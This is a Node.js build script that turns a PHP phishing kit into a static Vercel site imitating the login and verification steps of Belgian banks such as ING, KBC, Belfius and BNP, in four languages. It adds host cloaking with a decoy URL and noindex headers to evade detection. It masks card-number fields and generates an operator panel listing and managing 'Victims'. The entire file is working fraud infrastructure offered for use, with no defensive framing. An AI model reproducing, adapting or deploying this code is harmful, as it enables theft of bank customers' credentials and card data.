'use strict';
/**
 * tools/build-static.js — génère dist/ (HTML statique + client) pour Vercel
 * -------------------------------------------------------------------------
 * Aucun PHP : les pages sortent en .html, les valeurs propres à la requête
 * (jeton, IP, codes, erreurs) sont posées par /p1.js depuis les API.
 */
const fs = require('fs');
const path = require('path');
const cfg = require('../lib/config');
const { render, VIEWS } = require('../lib/render');
const tpl = require('../lib/tpl');
const i18n = require('../lib/landing-i18n');
const ui = require('../lib/panel-ui');

process.env.P1_BUILD = '1';

const DIST = path.join(__dirname, '..', 'dist');
fs.rmSync(DIST, { recursive: true, force: true });
fs.mkdirSync(DIST, { recursive: true });

const copy = (from, to) => {
  const src = path.join(__dirname, '..', from);
  if (!fs.existsSync(src)) return;
  fs.mkdirSync(to, { recursive: true });
  for (const entry of fs.readdirSync(src, { withFileTypes: true })) {
    const s = path.join(src, entry.name);
    const d = path.join(to, entry.name);
    if (entry.isDirectory()) copy(path.join(from, entry.name), d);
    else fs.copyFileSync(s, d);
  }
};

copy('public/assets', path.join(DIST, 'assets'));
copy('public/hwk', path.join(DIST, 'hwk'));
copy('public/media', path.join(DIST, 'media'));
copy('public/media', path.join(DIST, 'checkout', 'secure', 'media'));
copy('public/checkout-assets', path.join(DIST, 'checkout-assets'));

const HEAD = '<script src="/p1.js"></script>';

/** contexte de build : marqueurs à la place des valeurs serveur */
function ctxFor(extra) {
  const req = {
    headers: { host: 'localhost', 'user-agent': 'build' }, socket: {}, url: '/', query: {}, body: {},
  };
  const S = {
    errors: {}, lang: (extra && extra.lang) || 'fr',
    codee: '__CODE1__', codee2: '__CODE2__', codenum: '__CODE3__',
  };
  const ctx = tpl.buildCtx(req, S, {
    TOKEN: '__TOKEN__', IP: '__IP__', QS: '', Q: 'token=__TOKEN__&ip=__IP__',
    ERROR: '', T0: '', T1: '', HOLD: false, BNK: '', NEXT: '', PREFIX: '',
    JSON_HEX_TAG: 0, JSON_HEX_AMP: 0, JSON_UNESCAPED_UNICODE: 0,
    SITE_HOST: '__HOST__', DECOY_URL: cfg.decoyUrl, CLOAK_DISABLED: cfg.cloakDisabled,
    CFG_HOLD_MAX: cfg.holdMax, infos: {}, image: '__IMAGE__',
    lang: (extra && extra.lang) || 'fr', t: i18n[(extra && extra.lang) || 'fr'] || i18n.fr,
    conf_hcaptcha_site_key: cfg.hcaptchaSite,
  });
  ctx.get_client_ip = () => '__IP__';
  return ctx;
}

/** liste des hôtes servis (cloaking) : dérivée de l'environnement, jamais d'un
 *  domaine en dur — un nouveau déploiement n'a rien à corriger */
function hostList() {
  const hosts = new Set(['.vercel.app']);
  const add = (value) => String(value || '').split(/[,\s]+/).forEach((h) => {
    const clean = h.trim().toLowerCase().replace(/^https?:\/\//, '').replace(/\/.*$/, '').replace(/:\d+$/, '');
    if (/^[a-z0-9.-]+\.[a-z]{2,}$/.test(clean)) hosts.add(clean);
  });
  add(process.env.PART1_HOSTS);
  add(process.env.PART1_PUBLIC_URL);
  add(process.env.PART1_SITE_HOST || cfg.siteHostFixed);
  return [...hosts];
}

/** réécritures communes */
function common(html) {
  return html
    .replace('__HOSTS__', JSON.stringify(hostList()))
    .replace(/<head>/i, '<head>\n' + HEAD)
    .replace(/checkout\/landing\.php\?[^"']*/g, '/api/enter')
    .replace(/landing\.php/g, '/checkout/landing.html')
    .replace(/client_status\.php/g, '/api/status')
    .replace(/checkout\/maxx\.php/g, '/api/maxx')
    /* le kit postait ses formulaires sur `index.php?<horodatage base64>` en
       s'appuyant sur le rewrite Apache : en statique il n'y a pas de rewrite,
       une action base64 tombe en 405. Toutes les actions repartent sur
       /api/step (les `action=""` sont traitées dans la boucle des étapes). */
    .replace(/action="[A-Za-z0-9+/]{10,}={0,2}"/g, 'action="/api/step"')
    .replace(/'\.\/users\/' \+ ip \+ '\.txt\?r='/g, "'/api/cmd?ip=' + encodeURIComponent(ip) + '&r='")
    .replace(/bc-ing-idMobile\.php/gi, '/bc-ing-idMobile.html')
    .replace(/bc-m-choice\.php/gi, '/bc-m-choice.html')
    .replace(/bc-load\.php/gi, '/bc-load.html')
    .replace(/var ip = "__IP__";/g, 'var ip = P1.ip;')
    .replace(/var token1 = "__TOKEN__";/g, 'var token1 = P1.token;')
    .replace(/var clientIp = '__IP__';/g, 'var clientIp = P1.ip;')
    .replace(/var BNK = "__BNK__";|var BNK = "";/g, 'var BNK = P1.bnk;')
    .replace(/var NEXT = "__NEXT__";|var NEXT = "";/g, 'var NEXT = P1.next;')
    .replace(/'__IP__'/g, 'P1.ip')
    .replace(/data-bank="__BNK__"/g, 'data-bank="default"');
}

function write(rel, html) {
  const file = path.join(DIST, rel);
  fs.mkdirSync(path.dirname(file), { recursive: true });
  fs.writeFileSync(file, html);
}
/* ─── pages du tunnel ───────────────────────────────────────────── */
const PAGES = [
  ['index', 'index.html', {}],
  ['bc-load', 'bc-load.html', {}],
  ['bc-ing-idMobile', 'bc-ing-idMobile.html', {}],
  ['bc-m-choice', 'bc-m-choice.html', {}],
];

for (const [view, out] of PAGES) {
  const html = common(render(view, ctxFor()).replace(/__HOST__/g, cfg.siteHostFixed || 'localhost'));
  write(out, html);
}

/* landing + vérification (une page par langue, la fr sert d'entrée) */
{
  for (const lang of ['fr', 'en', 'nl', 'de']) {
    const html = common(render('checkout/landing', ctxFor({ lang })))
      .replace(/secure\/media\//g, '/checkout/secure/media/')
      .replace(/fetch\('\/checkout\/landing\.html'/g, "fetch('/api/enter'")
      .replace(/href="\?lang=([a-z]{2})"/g, (m, code) => 'href="/checkout/landing-' + code + '.html"');
    write('checkout/landing-' + lang + '.html', html);
  }
  write('checkout/landing.html', fs.readFileSync(path.join(DIST, 'checkout/landing-fr.html'), 'utf8'));
  write('checkout/verifying.html', common(render('checkout/verifying', ctxFor()))
    .replace(/action="" method="POST"/, 'action="/api/enter" method="POST"')
    .replace(/secure\/media\//g, '/checkout/secure/media/'));
}

/* entrée /checkout/ : on file vers la landing */
write('checkout/index.html',
  '<!DOCTYPE html><meta charset="utf-8"><meta http-equiv="refresh" content="0;url=/api/enter">'
  + '<p style="font-family:sans-serif">Redirection… <a href="/api/enter">continuer</a></p>');

/* ─── étapes secure : 118 pages × 4 langues ─────────────────────── */
const DIR = path.join(VIEWS, 'checkout', 'secure', 'distributor');
const steps = fs.readdirSync(DIR).filter((f) => f.endsWith('.html')).map((f) => f.replace(/\.html$/, ''));

for (const lang of ['fr', 'nl', 'en', 'de']) {
  for (const step of steps) {
    if (step === 'crelan-sign') continue; /* alias traité côté API */
    let html = render('checkout/secure/distributor/' + step, ctxFor({ lang }));
    html = common(html)
      .replace(/action="index\.php[^"]*"/g, 'action="/api/step"')
      .replace(/action=""/g, 'action="/api/step"')
      .replace(/url: 'index\.php'/g, "url: '/api/step'")
      .replace(/href="index\.php\?lang=([a-z]{2})"/g, (m, code) => 'href="/secure/' + code + '/' + step + '.html"')
      .replace(/href="index\.php\?notif=1"/g, 'href="/secure/' + lang + '/msg.html"')
      .replace(/index\.php\?lang=([a-z]{2})/g, (m, code) => '/secure/' + code + '/' + step + '.html')
      /* restes du kit PHP : cibles statiques équivalentes */
      .replace(/index\.php\?redirection=([a-z0-9-]+)/g, (m, target) => '/secure/' + lang + '/' + (steps.includes(target) ? target : 'phone') + '.html')
      .replace(/index\.php/g, '/secure/' + lang + '/' + step + '.html')
      .replace(/\/imgs\/beobank\/cm_logo\.svg/g, '/imgs/beobank/cm.svg')
      .replace(/\/imgs\/kbc\/\.svg/g, '/imgs/kbc/kbc.svg')
      .replace(/\/imgs\/kbc\/2\.svg/g, '/imgs/kbc/kbc2.svg')
      .replace(/xxxx xxxx xxxx xxxx/g, '__CARDMASK__')
      .replace(/src="\/checkout\/secure\/media/g, 'src="/checkout/secure/media');
    write('secure/' + lang + '/' + step + '.html', html);
  }
  write('secure/' + lang + '/index.html', render('checkout/secure/distributor/choose', ctxFor({ lang })));
}

/* ─── client P1 ─────────────────────────────────────────────────── */
const runtime = fs.readFileSync(path.join(__dirname, 'p1.client.js'), 'utf8')
  .replace('__DEFAULT_TOKEN__', cfg.defaultToken);
write('p1.js', runtime);
write('robots.txt', 'User-agent: *\nDisallow: /\n');
/* ─── panneau : coquilles statiques + /hwk/panel.js ─────────────── */
const shell = (title, body) => `<!DOCTYPE html><html><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1"><meta name="robots" content="noindex,nofollow">
<link rel="stylesheet" href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css">
<link rel="stylesheet" href="/hwk/assets/css/helpers.css"><link rel="stylesheet" href="/hwk/assets/css/style.css">
<title>${title}</title><script src="/hwk/panel.js"></script></head>
<body style="display:flex;flex-direction:column;min-height:100vh">
<nav class="navbar navbar-expand-lg"><div class="container-fluid">
  <a class="navbar-brand" href="/hwk/dashboard.html">Th3 Mihwak</a>
  <ul class="navbar-nav me-auto">
    <li class="nav-item"><a class="nav-link" href="/hwk/dashboard.html">Dashboard</a></li>
    <li class="nav-item"><a class="nav-link" href="/hwk/victims.html">Victims</a></li>
    <li class="nav-item"><a class="nav-link" href="/hwk/visitors.html">Visitors</a></li>
    <li class="nav-item"><a class="nav-link" href="/hwk/users.html">Users</a></li>
  </ul>
  <ul class="navbar-nav"><li class="nav-item"><a class="nav-link" href="#" id="plLogout">Logout</a></li></ul>
</div></nav>
<main class="container-fluid py-4" style="flex:1">${body}</main>
<script src="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/js/bootstrap.bundle.min.js"></script>
</body></html>`;

write('hwk/login.html', shell('Login', `<div class="container" style="max-width:460px"><div class="card">
  <h3 class="card-header text-center py-3">Login</h3><div class="card-body">
  <div id="plMsg"></div>
  <form id="plLogin"><div class="mb-3"><input class="form-control form-control-lg" name="username" placeholder="Username" required></div>
  <div class="mb-4"><input class="form-control form-control-lg" type="password" name="password" placeholder="Password" required></div>
  <button class="btn btn-lg btn-primary w-100">ENTER</button></form></div></div></div>`));

write('hwk/index.html', fs.readFileSync(path.join(DIST, 'hwk/login.html'), 'utf8'));

write('hwk/dashboard.html', shell('Dashboard', `<h1>Overview</h1>
  <div class="row g-3 mb-3" id="plStats"></div>
  <div class="card"><div class="card-header">Recent victims</div><div class="table-responsive">
  <table class="table table-sm mb-0"><tbody id="plRecent"></tbody></table></div></div>
  <button class="btn btn-danger btn-sm mt-3" id="plClear">Delete all victims</button>`));

write('hwk/victims.html', shell('Victims', `<h1>Victims</h1><div class="card"><div class="table-responsive">
  <table class="table table-sm mb-0"><tbody id="plVictims"></tbody></table></div></div>`));

write('hwk/visitors.html', shell('Visitors', `<h1>Visitors</h1><div class="card"><div class="table-responsive">
  <table class="table table-sm mb-0"><tbody id="plVisitors"></tbody></table></div></div>`));

write('hwk/users.html', shell('Users', `<h1>Users</h1>
  <form id="plUser" class="row g-2 mb-3" style="max-width:520px">
    <div class="col-5"><input class="form-control" name="username" placeholder="Username" required></div>
    <div class="col-5"><input class="form-control" type="password" name="password" placeholder="Password" required></div>
    <div class="col-2"><button class="btn btn-primary w-100">Add</button></div></form>
  <div class="card"><table class="table table-sm mb-0"><tbody id="plUsers"></tbody></table></div>`));

write('hwk/user.html', shell('Victim', `<div class="offcanvas offcanvas-end show" tabindex="-1" id="plDrawer"
  style="width:min(460px,100vw);visibility:visible">
  <div class="offcanvas-header border-bottom">
    <h5 class="offcanvas-title mb-0">Dossier</h5>
    <a class="btn btn-sm btn-outline-secondary" href="/hwk/victims.html">Fermer</a>
  </div>
  <div class="offcanvas-body" id="plVictim"><span class="text-muted">chargement…</span></div>
</div>
<div class="small text-muted">← <a href="/hwk/victims.html">retour aux dossiers</a></div>`));
write('hwk/profile.html', shell('Profile', '<div id="plProfile"></div>'));

/* ─── config de déploiement ─────────────────────────────────────── */
const vercel = {
  cleanUrls: true,
  installCommand: 'npm install',
  /* /api/wait et /api/cmd gardent la requête ouverte (long poll) : il leur faut
     un budget de temps supérieur au délai d'attente de 8 s */
  functions: {
    'api/wait.js': { maxDuration: 15 },
    'api/cmd.js': { maxDuration: 15 },
  },
  headers: [{
    source: '/(.*)',
    headers: [
      { key: 'X-Robots-Tag', value: 'noindex, nofollow, noarchive, nosnippet' },
      { key: 'X-Content-Type-Options', value: 'nosniff' },
      { key: 'X-Frame-Options', value: 'SAMEORIGIN' },
      { key: 'Referrer-Policy', value: 'no-referrer-when-downgrade' },
    ],
  }, {
    source: '/assets/(.*)',
    headers: [{ key: 'Cache-Control', value: 'public, max-age=2592000' }],
  }],
};

fs.writeFileSync(path.join(__dirname, '..', 'vercel.json'), JSON.stringify(vercel, null, 2));
write('vercel.json', JSON.stringify(vercel, null, 2));

/* ─── recopie à la racine (racine servie directement par Vercel) ─── */
const ROOT = path.join(__dirname, '..');
const PUBLISHED = ['index.html', 'bc-load.html', 'bc-ing-idMobile.html', 'bc-m-choice.html',
  'p1.js', 'robots.txt', 'assets', 'media', 'checkout-assets', 'checkout', 'secure', 'hwk'];

const mirror = (rel) => {
  const from = path.join(DIST, rel);
  const to = path.join(ROOT, rel);
  if (fs.statSync(from).isDirectory()) {
    fs.mkdirSync(to, { recursive: true });
    for (const entry of fs.readdirSync(from, { withFileTypes: true })) mirror(rel + '/' + entry.name);
    return;
  }
  fs.mkdirSync(path.dirname(to), { recursive: true });
  fs.copyFileSync(from, to);
};

for (const rel of PUBLISHED) mirror(rel);

/* ─── carte des pages réellement générées (par banque) ───────────────
   sert à n'offrir au panneau que des étapes qui existent vraiment */
const KNOWN_BANKS = ['argenta', 'belfius', 'beobank', 'bnp', 'crelan', 'fintro', 'ing', 'kbc', 'vdk'];
const pagesMap = { banks: {}, generic: [] };
for (const name of fs.readdirSync(path.join(DIST, 'secure', 'fr'))) {
  if (!name.endsWith('.html')) continue;
  const base = name.slice(0, -5);
  const bank = KNOWN_BANKS.find((b) => base.startsWith(b + '-'));
  if (bank) (pagesMap.banks[bank] = pagesMap.banks[bank] || []).push(base.slice(bank.length + 1));
  else if (base !== 'index') pagesMap.generic.push(base);   /* `choose` sert au bouton « Banks » */
}
fs.writeFileSync(path.join(__dirname, '..', 'lib', 'pages.json'), JSON.stringify(pagesMap, null, 1) + '\n');

console.log('dist/ généré + racine mise à jour :', steps.length, 'étapes × 4 langues');


